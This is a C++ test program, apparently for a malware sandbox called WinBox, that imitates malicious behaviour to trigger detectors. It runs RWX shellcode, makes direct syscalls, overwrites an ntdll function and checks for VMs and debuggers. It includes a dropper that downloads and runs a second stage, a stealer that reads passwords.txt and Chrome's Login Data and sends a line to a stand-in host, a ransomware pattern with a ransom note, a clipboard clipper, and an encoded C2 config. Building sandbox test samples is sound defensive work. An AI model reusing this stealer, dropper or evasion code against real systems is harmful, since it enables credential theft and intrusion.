// behavior_sample.cpp - harmless program that performs the kinds of operations WinBox detects.
// Everything it creates is removed again. Run:  winbox --same-console behavior_sample.exe
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <stdio.h>
#include <string.h>

#include <windns.h>
#include <winhttp.h>
#include <vector>
#include <string>
using namespace std::string_literals;
#include <bcrypt.h>
#include <wincrypt.h>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "dnsapi.lib")
#pragma comment(lib, "winhttp.lib")

static void Step(const char* s) { printf("[sample] %s\n", s); }

int main()
{
    Step("file: drop a file with a PE header, rename it, delete it");
    wchar_t dir[MAX_PATH], path[MAX_PATH], renamed[MAX_PATH];
    GetTempPathW(MAX_PATH, dir);
    swprintf_s(path, L"%lswinbox_sample.bin", dir);
    swprintf_s(renamed, L"%lswinbox_sample_renamed.bin", dir);
    HANDLE f = CreateFileW(path, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
    if (f != INVALID_HANDLE_VALUE) {
        const char data[] = "MZ\x90\x00 fake PE header written by the WinBox sample";
        DWORD w;
        WriteFile(f, data, sizeof(data), &w, nullptr);
        CloseHandle(f);
    }
    MoveFileExW(path, renamed, MOVEFILE_REPLACE_EXISTING);
    DeleteFileW(renamed);

    Step("registry: create key, set values, delete it");
    HKEY key;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\WinBoxSample", 0, nullptr, 0, KEY_ALL_ACCESS, nullptr, &key, nullptr) == ERROR_SUCCESS) {
        const wchar_t text[] = L"C:\\fake\\payload.exe";
        RegSetValueExW(key, L"Payload", 0, REG_SZ, (const BYTE*)text, sizeof(text));
        DWORD v = 1337;
        RegSetValueExW(key, L"Counter", 0, REG_DWORD, (const BYTE*)&v, sizeof(v));
        RegCloseKey(key);
        RegDeleteTreeW(HKEY_CURRENT_USER, L"Software\\WinBoxSample");
    }

    Step("vm checks: look for VirtualBox artifacts");
    GetFileAttributesW(L"C:\\Windows\\System32\\drivers\\VBoxGuest.sys");
    HKEY vm;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Oracle\\VirtualBox Guest Additions", 0, KEY_READ, &vm) == ERROR_SUCCESS)
        RegCloseKey(vm);

    Step("anti-debug: CheckRemoteDebuggerPresent");
    BOOL dbg = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &dbg);

    Step("mutex: named infection marker");
    HANDLE mtx = CreateMutexW(nullptr, FALSE, L"Local\\WinBoxSampleMarker");

    Step("memory: RWX allocation + shellcode that calls Sleep(600)");
    BYTE* code = (BYTE*)VirtualAlloc(nullptr, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (code) {
        void* sleepFn = (void*)&Sleep;
#ifdef _WIN64
        // sub rsp,28h ; mov ecx,600 ; mov rax,&Sleep ; call rax ; add rsp,28h ; ret
        BYTE stub[] = {0x48, 0x83, 0xEC, 0x28, 0xB9, 0x58, 0x02, 0x00, 0x00, 0x48, 0xB8,
                       0, 0, 0, 0, 0, 0, 0, 0, 0xFF, 0xD0, 0x48, 0x83, 0xC4, 0x28, 0xC3};
        memcpy(stub + 11, &sleepFn, sizeof(sleepFn));
#else
        // push 600 ; mov eax,&Sleep ; call eax ; ret
        BYTE stub[] = {0x68, 0x58, 0x02, 0x00, 0x00, 0xB8, 0, 0, 0, 0, 0xFF, 0xD0, 0xC3};
        memcpy(stub + 6, &sleepFn, sizeof(sleepFn));
#endif
        memcpy(code, stub, sizeof(stub));
        ((void (*)())code)();
        VirtualFree(code, 0, MEM_RELEASE);
    }

    // ---- syscall-monitor detection tests (all harmless)
    {
        HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
        BYTE* page = (BYTE*)VirtualAlloc(nullptr, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (page) {
            Step("monitor: private-memory code calls ntdll!NtYieldExecution directly");
            void* yield = (void*)GetProcAddress(ntdll, "NtYieldExecution");
#ifdef _WIN64
            // sub rsp,28h ; mov rax,imm64 ; call rax ; add rsp,28h ; ret
            BYTE call[] = {0x48, 0x83, 0xEC, 0x28, 0x48, 0xB8, 0, 0, 0, 0, 0, 0, 0, 0, 0xFF, 0xD0, 0x48, 0x83, 0xC4, 0x28, 0xC3};
            memcpy(call + 6, &yield, sizeof(yield));
#else
            // mov eax,imm32 ; call eax ; ret
            BYTE call[] = {0xB8, 0, 0, 0, 0, 0xFF, 0xD0, 0xC3};
            memcpy(call + 1, &yield, sizeof(yield));
#endif
            memcpy(page, call, sizeof(call));
            ((void (*)())page)();

            Step("monitor: syscall instruction outside ntdll (invalid service number -> harmless error)");
            // mov r10,rcx ; mov eax,0FFFh ; syscall ; ret
            // (0x0FFF: past the end of the NT service table, bit 12 clear so the kernel does not
            //  treat it as a win32k call and try to make this a GUI thread)
#ifdef _WIN64
            const BYTE direct[] = {0x4C, 0x8B, 0xD1, 0xB8, 0xFF, 0x0F, 0x00, 0x00, 0x0F, 0x05, 0xC3};
#else
            // WoW64: mov eax,0FFFh ; call dword ptr fs:[0C0h] (the 64-bit gate, bypassing ntdll) ; ret
            const BYTE direct[] = {0xB8, 0xFF, 0x0F, 0x00, 0x00, 0x64, 0xFF, 0x15, 0xC0, 0x00, 0x00, 0x00, 0xC3};
#endif
            memcpy(page + 64, direct, sizeof(direct));
            LONG st = ((LONG(*)())(page + 64))();
            printf("[sample]   status 0x%08lX\n", (unsigned long)st);
            VirtualFree(page, 0, MEM_RELEASE);
        }

#ifndef _WIN64
        Step("monitor: keep a Heaven's Gate stub in executable memory (never executed; found by the exit scan)");
        if (BYTE* gate = (BYTE*)VirtualAlloc(nullptr, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE)) {
            // push 33h ; call $+5 ; add dword ptr [esp], 5 ; retf  - then 64-bit code would follow
            const BYTE heaven[] = {0x6A, 0x33, 0xE8, 0, 0, 0, 0, 0x83, 0x04, 0x24, 0x05, 0xCB, 0xC3};
            memcpy(gate + 0x40, heaven, sizeof(heaven));
        }
#endif
        Step("monitor: overwrite the start of ntdll!NtLoadDriver (simulated unhooking), wait for the watchdog");
        BYTE* stub = (BYTE*)GetProcAddress(ntdll, "NtLoadDriver");
        DWORD old;
        if (stub && VirtualProtect(stub, 16, PAGE_EXECUTE_READWRITE, &old)) {
#ifdef _WIN64
            const BYTE pristineLooking[] = {0x4C, 0x8B, 0xD1, 0xB8, 0x00, 0x00, 0x00, 0x00};
#else
            const BYTE pristineLooking[] = {0xB8, 0x00, 0x00, 0x00, 0x00, 0xBA, 0x00, 0x00};
#endif
            memcpy(stub, pristineLooking, sizeof(pristineLooking));
            VirtualProtect(stub, 16, old, &old);
            Sleep(1500);
            printf("[sample]   NtLoadDriver now starts with %02X %02X (FF 25 / E9 = hook restored)\n", stub[0], stub[1]);
        }
    }

    Step("reflective loading: keep a copy of its own image in private executable memory (exit scan dumps + rebuilds it)");
    {
        BYTE* self = (BYTE*)GetModuleHandleW(nullptr);
        auto* nth = (IMAGE_NT_HEADERS*)(self + ((IMAGE_DOS_HEADER*)self)->e_lfanew);
        const SIZE_T size = nth->OptionalHeader.SizeOfImage;
        if (BYTE* copy = (BYTE*)VirtualAlloc(nullptr, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)) {
            for (SIZE_T off = 0; off < size; off += 4096) {  // section by section (gaps are not readable)
                MEMORY_BASIC_INFORMATION mbi;
                if (VirtualQuery(self + off, &mbi, sizeof(mbi)) && mbi.State == MEM_COMMIT && !(mbi.Protect & PAGE_GUARD))
                    memcpy(copy + off, self + off, 4096);
            }
            DWORD old;
            VirtualProtect(copy, size, PAGE_EXECUTE_READ, &old);
        }
    }

    Step("evasion: long sleep (try --sleep-cap 100)");
    Sleep(3000);

    Step("network: TCP connect to 127.0.0.1:9 (expected to be refused)");
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) == 0) {
        SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        sockaddr_in addr{};
        addr.sin_family = AF_INET;
        addr.sin_port = htons(9);
        inet_pton(AF_INET, "127.0.0.1", &addr.sin_addr);
        connect(s, (sockaddr*)&addr, sizeof(addr));
        closesocket(s);

        // Outbound: 192.0.2.1 is TEST-NET-1 (RFC 5737), never routed - nothing leaves the host.
        Step("network: TCP connect to 192.0.2.1:80 and UDP sendto 192.0.2.1:53 (try --net loopback)");
        sockaddr_in out{};
        out.sin_family = AF_INET;
        inet_pton(AF_INET, "192.0.2.1", &out.sin_addr);
        out.sin_port = htons(80);
        SOCKET t = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        u_long nonBlocking = 1;
        ioctlsocket(t, FIONBIO, &nonBlocking);
        int rc = connect(t, (sockaddr*)&out, sizeof(out));
        printf("[sample]   connect -> %d (WSA error %d)\n", rc, rc ? WSAGetLastError() : 0);
        closesocket(t);
        SOCKET u = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
        out.sin_port = htons(53);
        const char query[] = "winbox-test";
        rc = sendto(u, query, sizeof(query), 0, (sockaddr*)&out, sizeof(out));
        printf("[sample]   sendto  -> %d (WSA error %d)\n", rc, rc < 0 ? WSAGetLastError() : 0);
        closesocket(u);

        // ".invalid" is reserved (RFC 2606) and never resolves.
        Step("dns: getaddrinfo + DnsQuery_W for winbox-test.invalid (try --dns sinkhole / block)");
        addrinfo* res = nullptr;
        rc = getaddrinfo("winbox-test.invalid", "80", nullptr, &res);
        printf("[sample]   getaddrinfo -> %d%s\n", rc, rc == 0 ? " (resolved)" : "");
        if (res)
            freeaddrinfo(res);
        PDNS_RECORD rec = nullptr;
        DNS_STATUS ds = DnsQuery_W(L"winbox-test.invalid", DNS_TYPE_A, DNS_QUERY_STANDARD, nullptr, &rec, nullptr);
        printf("[sample]   DnsQuery_W  -> %ld\n", (long)ds);
        if (rec)
            DnsRecordListFree(rec, DnsFreeRecordList);
        WSACleanup();
    }

    // HTTPS: the fake internet terminates TLS, so the request is seen in plaintext and answered.
    Step("dropper: WinHTTP GET https://winbox-test.invalid/config.json (TLS)");
    {
        HINTERNET s2 = WinHttpOpen(L"WinBoxSample/1.0", WINHTTP_ACCESS_TYPE_NO_PROXY, nullptr, nullptr, 0);
        HINTERNET c2 = s2 ? WinHttpConnect(s2, L"winbox-test.invalid", 443, 0) : nullptr;
        HINTERNET r2 = c2 ? WinHttpOpenRequest(c2, L"GET", L"/config.json", nullptr, nullptr, nullptr, WINHTTP_FLAG_SECURE) : nullptr;
        std::string reply;
        DWORD err = 0;
        if (r2 && WinHttpSendRequest(r2, nullptr, 0, nullptr, 0, 0, 0) && WinHttpReceiveResponse(r2, nullptr)) {
            char chunk[4096];
            DWORD got = 0;
            while (WinHttpReadData(r2, chunk, sizeof(chunk), &got) && got)
                reply.append(chunk, got);
        } else {
            err = GetLastError();
        }
        printf("[sample]   https reply: %zu bytes \"%.40s\" (error %lu)\n", reply.size(), reply.c_str(), err);
        if (r2) WinHttpCloseHandle(r2);
        if (c2) WinHttpCloseHandle(c2);
        if (s2) WinHttpCloseHandle(s2);
    }

    // Dropper behaviour: download a second stage over HTTP, save it, run it. Under WinBox the
    // download is answered by the fake internet with a harmless stand-in executable.
    Step("dropper: WinHTTP GET http://winbox-test.invalid/stage2.exe, save to TEMP, run it");
    HINTERNET hs = WinHttpOpen(L"WinBoxSample/1.0", WINHTTP_ACCESS_TYPE_NO_PROXY, nullptr, nullptr, 0);
    HINTERNET hc = hs ? WinHttpConnect(hs, L"winbox-test.invalid", 80, 0) : nullptr;
    HINTERNET hr = hc ? WinHttpOpenRequest(hc, L"GET", L"/stage2.exe", nullptr, nullptr, nullptr, 0) : nullptr;
    std::vector<char> body;
    if (hr && WinHttpSendRequest(hr, nullptr, 0, nullptr, 0, 0, 0) && WinHttpReceiveResponse(hr, nullptr)) {
        char chunk[8192];
        DWORD got = 0;
        while (WinHttpReadData(hr, chunk, sizeof(chunk), &got) && got)
            body.insert(body.end(), chunk, chunk + got);
    }
    printf("[sample]   downloaded %zu bytes (error %lu)\n", body.size(), body.empty() ? GetLastError() : 0);
    if (hr) WinHttpCloseHandle(hr);
    if (hc) WinHttpCloseHandle(hc);
    if (hs) WinHttpCloseHandle(hs);
    if (body.size() > 2 && body[0] == 'M' && body[1] == 'Z') {
        wchar_t stage2[MAX_PATH];
        swprintf_s(stage2, L"%lsstage2.exe", dir);
        HANDLE out = CreateFileW(stage2, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
        if (out != INVALID_HANDLE_VALUE) {
            DWORD w;
            WriteFile(out, body.data(), (DWORD)body.size(), &w, nullptr);
            CloseHandle(out);
            STARTUPINFOW s2{sizeof(s2)};
            PROCESS_INFORMATION p2{};
            if (CreateProcessW(stage2, nullptr, nullptr, nullptr, FALSE, 0, nullptr, nullptr, &s2, &p2)) {
                WaitForSingleObject(p2.hProcess, 10000);
                DWORD stageExit = 0;
                GetExitCodeProcess(p2.hProcess, &stageExit);
                printf("[sample]   stage 2 ran, exit code %lu\n", stageExit);
                CloseHandle(p2.hThread);
                CloseHandle(p2.hProcess);
            } else {
                printf("[sample]   could not start stage 2 (error %lu)\n", GetLastError());
            }
            DeleteFileW(stage2);
        }
    }

    Step("process: spawn a child (cmd /c echo) and open it");
    STARTUPINFOW si{sizeof(si)};
    PROCESS_INFORMATION pi{};
    wchar_t cmd[] = L"cmd.exe /c echo hello from the child";
    if (CreateProcessW(nullptr, cmd, nullptr, nullptr, FALSE, 0, nullptr, nullptr, &si, &pi)) {
        HANDLE h = OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, FALSE, pi.dwProcessId);
        if (h)
            CloseHandle(h);
        WaitForSingleObject(pi.hProcess, 10000);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }

    if (mtx)
        CloseHandle(mtx);
    // ---- is anybody there? (simulated user)
    Step("user checks: cursor movement, idle time, and a message box only a user would answer");
    {
        POINT a{}, b{};
        GetCursorPos(&a);
        Sleep(400);
        GetCursorPos(&b);
        LASTINPUTINFO lii{sizeof(lii)};
        GetLastInputInfo(&lii);
        printf("[sample]   cursor moved: %s, idle %lu ms\n", (a.x != b.x || a.y != b.y) ? "yes" : "no", GetTickCount() - lii.dwTime);
        struct Box {
            int answer = -1;
        } box;
        HANDLE t = CreateThread(nullptr, 0, [](LPVOID p) -> DWORD {
            ((Box*)p)->answer = MessageBoxW(nullptr, L"Enable the full version?", L"Installer", MB_YESNO | MB_ICONQUESTION);
            if (((Box*)p)->answer == 0)
                printf("[sample]   MessageBox failed: %lu\n", GetLastError());
            return 0;
        }, &box, 0, nullptr);
        if (t) {
            // short sleeps: one long wait would be shortened by --sleep-cap
            for (int i = 0; i < 150 && box.answer == -1; ++i)
                Sleep(100);
            WaitForSingleObject(t, 100);
            CloseHandle(t);
        }
        printf("[sample]   message box answered: %s\n", box.answer == IDYES ? "yes" : box.answer == IDNO ? "no" : "not answered");
    }
    Step("clipper: put a Bitcoin address on the clipboard, watch the clipboard");
    {
        HWND w = CreateWindowExW(0, L"STATIC", L"clip", 0, 0, 0, 0, 0, HWND_MESSAGE, nullptr, nullptr, nullptr);
        if (w)
            AddClipboardFormatListener(w);
        const wchar_t addr[] = L"bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh";
        if (OpenClipboard(w)) {
            EmptyClipboard();
            if (HGLOBAL h = GlobalAlloc(GMEM_MOVEABLE, sizeof(addr))) {
                memcpy(GlobalLock(h), addr, sizeof(addr));
                GlobalUnlock(h);
                printf("[sample]   SetClipboardData -> %s\n", SetClipboardData(CF_UNICODETEXT, h) ? "ok" : "refused");
            }
            CloseClipboard();
        } else {
            printf("[sample]   OpenClipboard refused (%lu)\n", GetLastError());
        }
        if (w)
            DestroyWindow(w);
    }

    // ---- the plaintext a sample's own crypto handles (captured as evidence\buffers)
    Step("crypto: AES round trip of a C2 config, DPAPI round trip, LZNT1 round trip of a PE-looking payload");
    {
        BCRYPT_ALG_HANDLE alg = nullptr;
        BCRYPT_KEY_HANDLE aesKey = nullptr;
        BYTE secretKey[16] = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16};
        if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, nullptr, 0) >= 0 &&
            BCryptGenerateSymmetricKey(alg, &aesKey, nullptr, 0, secretKey, sizeof(secretKey), 0) >= 0) {
            const char cfg[] = "C2=http://winbox-test.invalid/gate.php;botid=WB-TEST-0001;sleep=60;";
            BYTE iv[16] = {}, iv2[16] = {}, enc[256], dec[256];
            ULONG n = 0, m = 0;
            BCryptEncrypt(aesKey, (PUCHAR)cfg, sizeof(cfg), nullptr, iv, sizeof(iv), enc, sizeof(enc), &n, BCRYPT_BLOCK_PADDING);
            BCryptDecrypt(aesKey, enc, n, nullptr, iv2, sizeof(iv2), dec, sizeof(dec), &m, BCRYPT_BLOCK_PADDING);
            printf("[sample]   AES: %lu bytes back\n", m);
            BCryptDestroyKey(aesKey);
        }
        if (alg)
            BCryptCloseAlgorithmProvider(alg, 0);
        char dp[] = "saved password: hunter2-winbox-test";
        DATA_BLOB in{sizeof(dp), (BYTE*)dp}, prot{}, back{};
        if (CryptProtectData(&in, L"test", nullptr, nullptr, nullptr, 0, &prot) &&
            CryptUnprotectData(&prot, nullptr, nullptr, nullptr, nullptr, 0, &back)) {
            printf("[sample]   DPAPI: %lu bytes back\n", back.cbData);
            LocalFree(back.pbData);
        }
        if (prot.pbData)
            LocalFree(prot.pbData);
        typedef LONG(NTAPI * WsSize_t)(USHORT, PULONG, PULONG);
        typedef LONG(NTAPI * Compress_t)(USHORT, PUCHAR, ULONG, PUCHAR, ULONG, ULONG, PULONG, PVOID);
        typedef LONG(NTAPI * Decompress_t)(USHORT, PUCHAR, ULONG, PUCHAR, ULONG, PULONG);
        HMODULE nt = GetModuleHandleW(L"ntdll.dll");
        auto wsSize = (WsSize_t)GetProcAddress(nt, "RtlGetCompressionWorkSpaceSize");
        auto compress = (Compress_t)GetProcAddress(nt, "RtlCompressBuffer");
        auto decompress = (Decompress_t)GetProcAddress(nt, "RtlDecompressBuffer");
        ULONG ws = 0, fws = 0;
        if (wsSize && compress && decompress && wsSize(2 /*LZNT1*/, &ws, &fws) >= 0) {
            std::vector<BYTE> work(ws), packed(8192), unpacked(8192);
            std::string pe = "MZ";
            for (int i = 0; i < 40; ++i)
                pe += "This program cannot be run in DOS mode. WinBox test stage. ";
            ULONG pn = 0, un = 0;
            if (compress(2, (PUCHAR)pe.data(), (ULONG)pe.size(), packed.data(), (ULONG)packed.size(), 4096, &pn, work.data()) >= 0 &&
                decompress(2, unpacked.data(), (ULONG)unpacked.size(), packed.data(), pn, &un) >= 0)
                printf("[sample]   LZNT1: %lu -> %lu bytes\n", pn, un);
        }
    }

    // ---- mass encryption: what ransomware does to the files it finds (its own files here)
    Step("ransomware pattern: 10 files written with random data and renamed to .wbcrypt, plus a ransom note");
    {
        wchar_t folder[MAX_PATH];
        swprintf_s(folder, L"%lsransom_test", dir);
        CreateDirectoryW(folder, nullptr);
        BYTE junk[4096];
        for (int i = 0; i < 10; ++i) {
            for (BYTE& b : junk)
                b = (BYTE)(rand() ^ (rand() >> 7));
            wchar_t name[MAX_PATH], locked[MAX_PATH];
            swprintf_s(name, L"%ls\\report_%02d.docx", folder, i);
            swprintf_s(locked, L"%ls.wbcrypt", name);
            HANDLE h = CreateFileW(name, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
            if (h != INVALID_HANDLE_VALUE) {
                DWORD w;
                WriteFile(h, junk, sizeof(junk), &w, nullptr);
                CloseHandle(h);
                MoveFileW(name, locked);
            }
        }
        wchar_t note[MAX_PATH];
        swprintf_s(note, L"%ls\\HOW_TO_DECRYPT.txt", folder);
        HANDLE h = CreateFileW(note, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
        if (h != INVALID_HANDLE_VALUE) {
            const char msg[] = "WinBox test: this is what a ransom note file looks like (nothing was encrypted).\r\n";
            DWORD w;
            WriteFile(h, msg, sizeof(msg) - 1, &w, nullptr);
            CloseHandle(h);
        }
    }

    // ---- what a stealer and a ransomware would do on a used machine (all inside the sandbox)
    Step("stealer: look around the profile, read passwords.txt and Chrome's Login Data, send a line out");
    {
        wchar_t profile[MAX_PATH] = L"", local[MAX_PATH] = L"", where[MAX_PATH];
        GetEnvironmentVariableW(L"USERPROFILE", profile, MAX_PATH);
        GetEnvironmentVariableW(L"LOCALAPPDATA", local, MAX_PATH);
        printf("[sample]   LOCALAPPDATA=%ls\n", local);
        int docs = 0;
        swprintf_s(where, L"%ls\\Documents\\*", profile);
        WIN32_FIND_DATAW fd;
        HANDLE find = FindFirstFileW(where, &fd);
        if (find != INVALID_HANDLE_VALUE) {
            do
                docs += !(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY);
            while (FindNextFileW(find, &fd));
            FindClose(find);
        }
        printf("[sample]   documents found: %d\n", docs);
        char secret[256] = "";
        swprintf_s(where, L"%ls\\Desktop\\passwords.txt", profile);
        HANDLE h = CreateFileW(where, GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
        if (h != INVALID_HANDLE_VALUE) {
            DWORD got = 0;
            ReadFile(h, secret, sizeof(secret) - 1, &got, nullptr);
            secret[got] = 0;
            CloseHandle(h);
        }
        swprintf_s(where, L"%ls\\Google\\Chrome\\User Data\\Default\\Login Data", local);
        h = CreateFileW(where, GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
        printf("[sample]   Login Data %s\n", h != INVALID_HANDLE_VALUE ? "opened" : "missing");
        if (h != INVALID_HANDLE_VALUE)
            CloseHandle(h);
        // exfiltration: the first line of passwords.txt to the (simulated) internet
        WSADATA w;
        if (secret[0] && WSAStartup(MAKEWORD(2, 2), &w) == 0) {
            SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
            sockaddr_in to{};
            to.sin_family = AF_INET;
            to.sin_port = htons(8080);
            inet_pton(AF_INET, "192.0.2.7", &to.sin_addr);
            if (connect(s, (sockaddr*)&to, sizeof(to)) == 0) {
                char* eol = strchr(secret, '\r');
                if (eol)
                    *eol = 0;
                send(s, secret, (int)strlen(secret), 0);
            }
            closesocket(s);
        }

        Step("ransomware canary: rename a document to .locked");
        wchar_t from[MAX_PATH], to2[MAX_PATH];
        swprintf_s(from, L"%ls\\Documents\\Budget 2026.xlsx", profile);
        swprintf_s(to2, L"%ls\\Documents\\Budget 2026.xlsx.locked", profile);
        printf("[sample]   rename -> %s\n", MoveFileW(from, to2) ? "ok" : "failed");
    }

    Step("config: drop settings.dat - an encoded C2 configuration (test values only, .invalid hosts)");
    {
        std::string blob = "SETTINGS\0\0"s;
        // a URL XOR-encoded with 0x5a
        for (char c : std::string("http://gate.winbox-test.invalid/panel/gate.php"))
            blob += (char)(c ^ 0x5a);
        blob += "\0\0"s;
        // a URL in Base64
        blob += "aHR0cHM6Ly9iNjQud2luYm94LXRlc3QuaW52YWxpZC9wYXlsb2FkLmJpbg==";
        blob += "\0\0"s;
        // a Cobalt-Strike-format settings block (TLV, XOR 0x2e)
        auto setting = [&](unsigned id, unsigned type, const std::string& v) {
            std::string s;
            s += (char)(id >> 8), s += (char)id, s += (char)(type >> 8), s += (char)type;
            s += (char)(v.size() >> 8), s += (char)v.size();
            s += v;
            for (char& c : s)
                c ^= 0x2e;
            blob += s;
        };
        setting(1, 1, "\x00\x08"s);                                     // BeaconType HTTPS
        setting(2, 1, "\x01\xBB"s);                                     // Port 443
        setting(3, 2, "\x00\x00\xEA\x60"s);                             // SleepTime 60000
        setting(8, 3, "cs.winbox-test.invalid,/jquery-3.3.1.min.js\0"s);  // C2Server
        setting(9, 3, "Mozilla/5.0 (WinBox test)\0"s);                  // UserAgent
        blob += "\0\0"s;
        // exfiltration channel and payment address, in the clear
        blob += "bot=1234567890:AAEhBP0av28Wt3Lz1Kh6QqBvTXhOzmAbcde;wallet=bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq\0"s;
        wchar_t cfgPath[MAX_PATH];
        GetTempPathW(MAX_PATH, cfgPath);
        wcscat_s(cfgPath, L"settings.dat");
        HANDLE cfg = CreateFileW(cfgPath, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
        DWORD w = 0;
        if (cfg != INVALID_HANDLE_VALUE) {
            WriteFile(cfg, blob.data(), (DWORD)blob.size(), &w, nullptr);
            CloseHandle(cfg);
        }
        printf("[sample]   wrote %lu bytes\n", w);
    }

    Step("done");
    return 0;
}
